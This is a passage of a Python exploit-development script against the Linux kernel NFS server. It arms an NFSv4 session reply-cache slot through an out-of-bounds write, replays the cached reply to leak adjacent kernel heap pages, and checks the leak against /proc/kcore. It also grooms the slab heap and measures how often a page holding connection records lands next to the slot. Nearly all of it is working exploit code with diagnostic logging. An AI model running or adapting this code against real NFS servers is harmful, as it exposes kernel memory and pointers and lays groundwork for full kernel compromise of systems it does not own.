    got = F.leak_once(nf, sid, w, m[w]["seqid"] + 1, m[w]["seqid"] + 2, debug=True)
    at = P.read_slot(kc, taddr)
    L("[T2] target after the two writes: seqid=%#x status=%#x datalen=%d"
      " opcnt=%d flags=%#04x gi=%#x uid=%d"
      % (at["seqid"], at["status"], at["datalen"], at["opcnt"], at["flags"],
         at["gi"], at["uid"]))
    if not got:
        L("[T2] leak_once FAILED (nfsd died or the slot was not replayable)")
        return 5
    sc, blob = got
    L("[T2] replay seqid=%#x -> blob=%d bytes" % (sc, len(blob)))
    truth = kc.read(taddr + 0x47, len(blob))
    first = next((i for i in range(len(blob)) if blob[i] != truth[i]), None)
    L("[T2] blob[0:32]=%s" % blob[:32].hex())
    L("[T2] kcore[t+0x47:]=%s" % truth[:32].hex())
    L("[T2] blob == kcore.read(t+0x47,%d): %s (first mismatch %s)"
      % (len(blob), first is None, first))
    for hyp in (0x43, 0x47, 0x4b):
        L("[T2]   hypothesis window=t+%#04x first64 match=%s"
          % (hyp, kc.read(taddr + hyp, 64) == blob[:64]))
    L("[T2] blob[%#x:%#x] = slot page slack || next page head = %s"
      % (max(0, nxt - 16), nxt + 16, blob[max(0, nxt - 16):nxt + 16].hex()))
    L("[T2] leaked next-page slice (%d bytes) == kcore page %#x[0..%d): %s"
      % (len(blob) - nxt, np_, len(blob) - nxt,
         blob[nxt:] == kc.read(np_, len(blob) - nxt)))
    nraw = kc.read(np_, 0x1000)
    recs = conn_recs(blob, start=nxt, step=1)
    L("[T2] next page kind (kcore)=%s ; conn-like records in the leaked slice=%d"
      " (kcore page has %d)" % (page_kind(nraw), len(recs), len(conn_recs(nraw))))
    for r in recs[:8]:
        L("      page+%#04x xp=%#x nx=%#x pr=%#x cb=%#x ses=%#x flags=%d"
          % (r["o"] - nxt, r["xp"], r["nx"], r["pr"], r["cb"], r["ses"],
             r["flags"]))
    with open(os.path.join(HERE, "aimed_inst1_tail.bin"), "wb") as fh:
        fh.write(blob)
    with open(os.path.join(HERE, "aimed_inst1_tail.json"), "w") as fh:
        json.dump(dict(sid=sid.hex(), t=t, w=w, taddr=taddr, seqid=sc,
                       next_off=nxt, next_page=np_, blob_len=len(blob),
                       exact=(first is None),
                       t_after={k: v for k, v in at.items() if k != "raw"}), fh,
                  indent=1)
    return 0


# ============================================================== mode: live
def mode_live(nrep=30, nslot=42, nfill=0):
    """T3: live re-read proof + DRC on one armed slot."""
    F.DATALEN, F.NSLOTS = DATALEN, 42
    nf = F.NFS(HOST, PORT)
    clid = f_exchange(nf)
    kc = KCore()
    sid = t = w = taddr = None
    for attempt in range(6):
        sid = f_session(nf, clid, nslot)
        f_prime(nf, sid, nslot)
        sess, _ = P.find_session(kc, sid)
        if not sess:
            L("[!] session not in kcore")
            return 3
        m = slot_by_index(kc, sess, nslot)
        tr = succ_map(m)
        cand = [(i, tr[i]) for i in range(nslot)
                if tr[i] is not None and m[tr[i]]["page"] == m[i]["page"]]
        if cand:
            break
        cand = []
    if not cand:
        L("[T3] no in-page anchor")
        return 4
    w, t = cand[0]
    taddr = m[t]["addr"]
    np_ = (taddr & ~0xFFF) + 0x1000
    nxt = 0x1000 - ((taddr + 0x47) & 0xFFF)
    L("[T3] session=%s w=%d(off %#x) -> t=%d(off %#x) ; window=[%#x,%#x) ;"
      " %d bytes of the next page %#x are inside it (%s)"
      % (sid.hex(), w, m[w]["off"], t, m[t]["off"], taddr + 0x47,
         taddr + 0x47 + DATALEN, DATALEN - nxt, np_,
         page_kind(kc.read(np_, 0x1000))))
    F.SEEN.clear()
    got = F.leak_once(nf, sid, w, m[w]["seqid"] + 1, m[w]["seqid"] + 2)
    if not got:
        L("[T3] leak_once FAILED")
        return 5
    sc, blob1 = got
    L("[T3] armed: seqid=%#x datalen=%d gi=%#x flags=%#04x ; replay seqid=%#x"
      " blob=%d ; blob==kcore: %s"
      % (P.read_slot(kc, taddr)["seqid"], P.read_slot(kc, taddr)["datalen"],
         P.read_slot(kc, taddr)["gi"], P.read_slot(kc, taddr)["flags"], sc,
         len(blob1), blob1 == kc.read(taddr + 0x47, len(blob1))))
    L("[BEFORE] blob[%#x:%#x]=%s" % (nxt, nxt + 48, blob1[nxt:nxt + 48].hex()))
    # ---- legitimate change: 24 new conns + 42 new 64-byte group_infos
    keep = []
    nf2 = F.NFS(HOST, PORT)
    for i in range(24):
        c = F.NFS(HOST, PORT)
        keep.append(c)
        c.call(F.compound(b"", [F.sequence(sid, MARKSEQ + 2, 0, 1)]))
    g = f_session(nf2, f_exchange(nf2), nslot)
    f_prime(nf2, g, nslot, uid0=6100, gid0=9100)
    blob2 = f_replay(nf, sid, sc, t)
    if blob2 is None:
        L("[T3] re-read after the change FAILED")
        return 6
    ch = [i for i in range(min(len(blob1), len(blob2))) if blob1[i] != blob2[i]]
    L("[T3] AFTER 24 conns + 42 group_info: blob=%d changed=%d (next-page part"
      " %d) ; blob2==kcore: %s"
      % (len(blob2), len(ch), sum(1 for i in ch if i >= nxt),
         blob2 == kc.read(taddr + 0x47, len(blob2))))
    L("[AFTER ] blob[%#x:%#x]=%s" % (nxt, nxt + 48, blob2[nxt:nxt + 48].hex()))
    for i in ch[:10]:
        L("       blob+%#05x  %02x -> %02x" % (i, blob1[i], blob2[i]))
    # ---- DRC: consecutive re-reads
    okn, first = 0, None
    for i in range(nrep):
        b = f_replay(nf, sid, sc, t)
        live = bool(b) and b == kc.read(taddr + 0x47, len(b))
        if live:
            okn += 1
        elif first is None:
            first = (i, None if b is None else len(b))
    L("[DRC] %d consecutive re-reads of the same slot: %d still byte-equal to"
      " live kcore (first failure: %s)" % (nrep, okn, first))
    with open(os.path.join(HERE, "aimed_inst1_live.json"), "w") as fh:
        json.dump(dict(sid=sid.hex(), w=w, t=t, taddr=taddr, seqid=sc,
                       next_off=nxt, changed=len(ch), drc_ok=okn, nrep=nrep,
                       before=blob1[nxt:nxt + 64].hex(),
                       after=blob2[nxt:nxt + 64].hex()), fh, indent=1)
    return 0


# ============================================================== mode: rate
def groom_preconn(nf, sid, k):
    keep = []
    for _ in range(k):
        c = RPC()
        keep.append(c)
        seq(c, sid, MARKSEQ + 2, 0, 1)
    return keep


def mode_rate(n=10, groom="none"):
    """T4: how often is the physical page right after the kmalloc-96 slot page
    a kmalloc-64 slab page holding nfsd4_conn records?  Classification is done
    on /proc/kcore (ground truth); no OOB write is issued, so the guest
    survives the whole run.

    groom=none      victim session only (its priming allocates 42 group_infos)
    groom=preconn   64 nfsd4_conns allocated on the session *after* the slots
    groom=fill     one 42-slot filler session before the victim
    """
    clid = None
    rows, hit, kinds = [], 0, {}
    for a in range(int(n)):
        try:
            nf = RPC()
            if clid is None:
                clid = exchange_id(nf)
            t0 = time.time()
            if groom == "fill":
                create_sess(nf, clid, 500 + a, 42)
            conns = []
            if groom in ("pre", "both"):
                for _ in range(64):
                    c = RPC()
                    conns.append(c)
            sid, _, reqs = create_sess(nf, clid, 100 + a, 42)
            prime(nf, sid, 42, uid0=5000 + 100 * (a % 50))
            kc = KCore()
            sess, _ = P.find_session(kc, sid)
            if not sess:
                L("[a%02d] session missing in kcore" % a)
                rows.append(dict(a=a, err="no kcore session"))
                continue
            m = slot_by_index(kc, sess, 42)
            tr = succ_map(m)
            inpage = sum(1 for i in range(42)
                         if tr[i] is not None and m[tr[i]]["page"] == m[i]["page"])
            t, w, taddr = find_tail(m)
            if t is None:
                rows.append(dict(a=a, err="no 0xF60 slot",
                                 pages=page_counts(m)))
                L("[a%02d] pages=%s NO 0xF60 slot ; in-page Succ %d/42 (%.1fs)"
                  % (a, page_counts(m), inpage, time.time() - t0))
                nf.close()
                continue
            if groom in ("pre", "both"):
                for c in conns:
                    seq(c, sid, MARKSEQ + 2, 0, 1)
            if groom in ("post", "both"):
                for _ in range(64):
                    c = RPC()
                    conns.append(c)
                    seq(c, sid, MARKSEQ + 2, 0, 1)
            np = (taddr & ~0xFFF) + 0x1000
            kind, recs, raw, err = classify_page(kc, np)
            kinds[kind] = kinds.get(kind, 0) + 1
            hit += (kind == "a")
            prev = kc.read(np - 0x1000, 0x1000)
            rows.append(dict(a=a, sid=sid.hex(), pages=page_counts(m), t=t, w=w,
                             taddr=taddr, next_page=np, kind=kind,
                             nrec=len(recs), inpage=inpage,
                             other=page_kind(raw) if raw else "",
                             slot_page_kind=page_kind(prev),
                             recs=recs[:64],
                             fill=[0x1000 - len(raw.lstrip(b"\0"))]))
            L("[a%02d] pages=%s in-page Succ=%d/42 | slot page %s | next page"
              " %#x -> (%s) conns=%d (%s) (%.1fs)"
              % (a, page_counts(m), inpage, page_kind(prev), np, kind,
                 len(recs), page_kind(raw) if raw else "", time.time() - t0))
            for r in recs[:6]:
                L("       conn page+%#04x xp=%#x nx=%#x pr=%#x cb=%#x ses=%#x"
                  " flags=%d" % (r["o"], r["xp"], r["nx"], r["pr"], r["cb"],
                                 r["ses"], r["flags"]))
            L("       running (a)=%d/%d = %.2f  kinds=%s"
              % (hit, a + 1, hit / float(a + 1), kinds))
            nf.close()
            for c in conns:
                c.close()
        except (OSError, RuntimeError) as exc:
            L("[a%02d] ABORT: %r" % (a, exc))
            rows.append(dict(a=a, err=repr(exc)))
            break
    L("")
    L("[T4] groom=%s attempts=%d (a)=%d rate=%.3f kinds=%s"
      % (groom, len(rows), hit, hit / float(max(1, len(rows))), kinds))
    with open(os.path.join(HERE, "aimed_inst1_rate_%s.json" % groom), "w") as fh:
        json.dump(dict(groom=groom, rows=rows, hit=hit, kinds=kinds), fh, indent=1)
    return 0


MODES = dict(map=mode_map, facts=mode_facts, marker=mode_marker,
             freechunk=mode_freechunk, tail=mode_tail, live=mode_live,
             rate=mode_rate)


def main():
    mode = sys.argv[1] if len(sys.argv) > 1 else "map"
    args = sys.argv[2:]
    if mode not in MODES:
        L(__doc__)
        return 2
    conv = (lambda a: a) if mode in ("rate",) else int
    t0 = time.time()
    out = os.environ.get("AIM_OUT", "aimed_inst1_%s.log" % mode)
    _fh[0] = open(os.path.join(HERE, out), "w")
    try:
        L("# mode=%s args=%s host=%s:%d datalen=%d"
          % (mode, args, HOST, PORT, DATALEN))
        rc = MODES[mode](*[conv(a) for a in args])
    finally:
        L("[%.1fs]" % (time.time() - t0))
        _fh[0].close()
        _fh[0] = None
    return rc


if __name__ == "__main__":
    sys.exit(main())
